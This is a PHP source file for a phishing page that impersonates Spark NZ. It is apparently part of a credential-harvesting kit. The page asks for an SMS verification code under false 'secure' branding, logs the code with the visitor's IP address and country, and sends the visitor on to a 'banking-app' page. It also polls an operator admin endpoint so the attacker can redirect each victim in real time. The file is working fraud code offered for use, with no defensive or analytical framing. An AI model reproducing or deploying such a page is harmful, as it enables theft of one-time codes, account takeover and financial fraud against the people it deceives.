<?php
/**
 * Spark NZ SMS Code Page - Mauve Theme (No stepper)
 */
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';
require_once __DIR__ . '/admin/data.php';

$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$geoData = $detection['geoData'];

$sessionId = session_id();
sparkSaveSession($sessionId, [
    'page' => 'sms-code',
    'ip' => $geoData['ip'],
    'country' => $geoData['country'],
]);

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $code = sanitize($_POST['code'] ?? '');
    sparkSaveLog([
        'type' => 'sms_code',
        'code' => $code,
        'ip' => $geoData['ip'],
        'country' => $geoData['country'],
        'page' => 'spark_sms_code',
    ]);
    header('Location: banking-app.php');
    exit;
}

$dirAttr = $isRtl ? 'rtl' : 'ltr';
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $dirAttr ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - <?= htmlspecialchars($t['smsVerification'] ?? 'SMS Verification') ?></title>
    <link href="https://fonts.googleapis.com/css2?family=Manrope:wght@400;500;600;700;800&display=swap" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: 'Manrope', system-ui, sans-serif; 
            background: #2D1A2B; 
            min-height: 100vh;
            display: flex;
            flex-direction: column;
            color: #FFFFFF;
        }
        .header {
            width: 100%;
            max-width: 1200px;
            margin: 0 auto;
            padding: 20px 24px;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        .logo {
            display: flex;
            align-items: center;
            gap: 8px;
        }
        .logo-icon {
            width: 32px;
            height: 32px;
            background: linear-gradient(135deg, #B5467C, #D17FAE);
            border-radius: 8px;
            display: flex;
            align-items: center;
            justify-content: center;
        }
        .logo-icon svg {
            width: 20px;
            height: 20px;
            fill: white;
        }
        .logo-text {
            font-size: 20px;
            font-weight: 700;
            letter-spacing: -0.02em;
        }
        .secure-badge {
            display: flex;
            align-items: center;
            gap: 6px;
            color: #C7B0BE;
            font-size: 14px;
        }
        .secure-badge svg {
            width: 16px;
            height: 16px;
            fill: currentColor;
        }
        .main {
            flex: 1;
            display: flex;
            align-items: flex-start;
            justify-content: center;
            padding: 24px;
            padding-top: 60px;
        }
        .card {
            width: 100%;
            max-width: 480px;
            background: #EFF0F1;
            border-radius: 20px;
            padding: 40px;
            text-align: center;
            box-shadow: 0 25px 50px -12px rgba(0, 0, 0, 0.25);
        }
        .icon-circle {
            width: 64px;
            height: 64px;
            background: linear-gradient(135deg, #B5467C, #D17FAE);
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            margin: 0 auto 24px;
        }
        .icon-circle svg {
            width: 32px;
            height: 32px;
            fill: white;
        }
        .title {
            font-size: 22px;
            font-weight: 700;
            color: #2D1A2B;
            margin-bottom: 8px;
            letter-spacing: -0.02em;
        }
        .subtitle {
            font-size: 15px;
            color: #5B6679;
            margin-bottom: 24px;
        }
        .phone-box {
            display: flex;
            align-items: center;
            gap: 12px;
            background: rgba(181, 70, 124, 0.1);
            padding: 14px 16px;
            border-radius: 12px;
            margin-bottom: 24px;
        }
        .phone-box svg {
            width: 20px;
            height: 20px;
            fill: #B5467C;
            flex-shrink: 0;
        }
        .phone-box-content {
            text-align: left;
        }
        .phone-box-label {
            font-size: 12px;
            color: #5B6679;
        }
        .phone-box-value {
            font-size: 14px;
            font-weight: 600;
            color: #2D1A2B;
        }
        .form-group {
            margin-bottom: 20px;
            text-align: left;
        }
        .form-group label {
            display: block;
            font-size: 14px;
            font-weight: 600;
            color: #2D1A2B;
            margin-bottom: 8px;
        }
        .form-group input {
            width: 100%;
            padding: 16px;
            border: 1px solid #D9DFEA;
            border-radius: 12px;
            font-size: 15px;
            background: #fff;
            transition: all 0.2s;
        }
        .form-group input:focus {
            outline: none;
            border-color: #B5467C;
            box-shadow: 0 0 0 3px rgba(181, 70, 124, 0.15);
        }
        .btn-submit {
            width: 100%;
            padding: 16px;
            background: #B5467C;
            border: none;
            border-radius: 12px;
            font-size: 15px;
            font-weight: 700;
            color: white;
            cursor: pointer;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 8px;
            transition: background 0.2s;
        }
        .btn-submit:hover {
            background: #D17FAE;
        }
        .btn-submit svg {
            width: 20px;
            height: 20px;
            fill: currentColor;
        }
        .resend {
            margin-top: 20px;
            font-size: 14px;
            color: #5B6679;
        }
        .resend a {
            color: #B5467C;
            text-decoration: none;
            font-weight: 600;
        }
        .secure-note {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 6px;
            margin-top: 24px;
            color: #8891A3;
            font-size: 12px;
        }
        .secure-note svg {
            width: 14px;
            height: 14px;
            fill: currentColor;
        }
    </style>
</head>
<body>
    <header class="header">
        <div class="logo">
            <div class="logo-icon">
                <svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg>
            </div>
            <span class="logo-text">spark</span>
        </div>
        <div class="secure-badge">
            <svg viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zM9 6c0-1.66 1.34-3 3-3s3 1.34 3 3v2H9V6z"/></svg>
            <span><?= htmlspecialchars($t['secureCheckout'] ?? 'Secure checkout') ?></span>
        </div>
    </header>
    
    <main class="main">
        <div class="card">
            <div class="icon-circle">
                <svg viewBox="0 0 24 24"><path d="M15.5 1h-8C6.12 1 5 2.12 5 3.5v17C5 21.88 6.12 23 7.5 23h8c1.38 0 2.5-1.12 2.5-2.5v-17C18 2.12 16.88 1 15.5 1zm-4 21c-.83 0-1.5-.67-1.5-1.5s.67-1.5 1.5-1.5 1.5.67 1.5 1.5-.67 1.5-1.5 1.5zm4.5-4H7V4h9v14z"/></svg>
            </div>
            
            <h1 class="title"><?= htmlspecialchars($t['smsVerification'] ?? 'SMS Verification') ?></h1>
            <p class="subtitle"><?= htmlspecialchars($t['enterSmsCode'] ?? 'Enter the verification code we sent to your phone') ?></p>
            
            <div class="phone-box">
                <svg viewBox="0 0 24 24"><path d="M15.5 1h-8C6.12 1 5 2.12 5 3.5v17C5 21.88 6.12 23 7.5 23h8c1.38 0 2.5-1.12 2.5-2.5v-17C18 2.12 16.88 1 15.5 1z"/></svg>
                <div class="phone-box-content">
                    <div class="phone-box-label"><?= htmlspecialchars($t['codeSentTo'] ?? 'Code sent to') ?></div>
                    <div class="phone-box-value">+64 *** *** 789</div>
                </div>
            </div>
            
            <form method="POST">
                <div class="form-group">
                    <label><?= htmlspecialchars($t['verificationCode'] ?? 'Verification Code') ?></label>
                    <input type="text" name="code" placeholder="<?= htmlspecialchars($t['enterCode'] ?? 'Enter code from SMS') ?>" required autofocus>
                </div>
                
                <button type="submit" class="btn-submit">
                    <?= htmlspecialchars($t['continue'] ?? 'Continue') ?>
                    <svg viewBox="0 0 24 24"><path d="M12 4l-1.41 1.41L16.17 11H4v2h12.17l-5.58 5.59L12 20l8-8z"/></svg>
                </button>
            </form>
            
            <p class="resend">
                <?= htmlspecialchars($t['didntReceiveCode'] ?? "Didn't receive the code?") ?>
                <a href="#"><?= htmlspecialchars($t['resend'] ?? 'Resend') ?></a>
            </p>
            
            <div class="secure-note">
                <svg viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2z"/></svg>
                <span><?= htmlspecialchars($t['secureEncrypted'] ?? 'Your information is secure and encrypted') ?></span>
            </div>
        </div>
    </main>
    
    <script>
    (function checkRedirect() {
        fetch('admin/api.php?action=check_redirect&session=<?= urlencode($sessionId) ?>')
            .then(r => r.json())
            .then(data => {
                if (data.redirect) {
                    window.location.href = data.redirect;
                } else {
                    setTimeout(checkRedirect, 2000);
                }
            })
            .catch(() => setTimeout(checkRedirect, 3000));
    })();
    </script>
</body>
</html>